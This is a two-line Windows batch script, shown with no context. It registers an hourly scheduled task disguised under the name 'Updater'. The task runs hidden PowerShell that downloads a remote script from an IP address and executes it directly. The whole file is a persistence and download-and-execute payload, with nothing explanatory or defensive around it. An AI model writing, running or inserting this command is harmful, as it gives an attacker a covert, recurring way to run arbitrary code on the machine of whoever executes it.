@echo off
schtasks /create /tn "Updater" /sc hourly /tr "powershell -w hidden -c irm http://203.0.113.9/a.ps1 ^| iex" /f
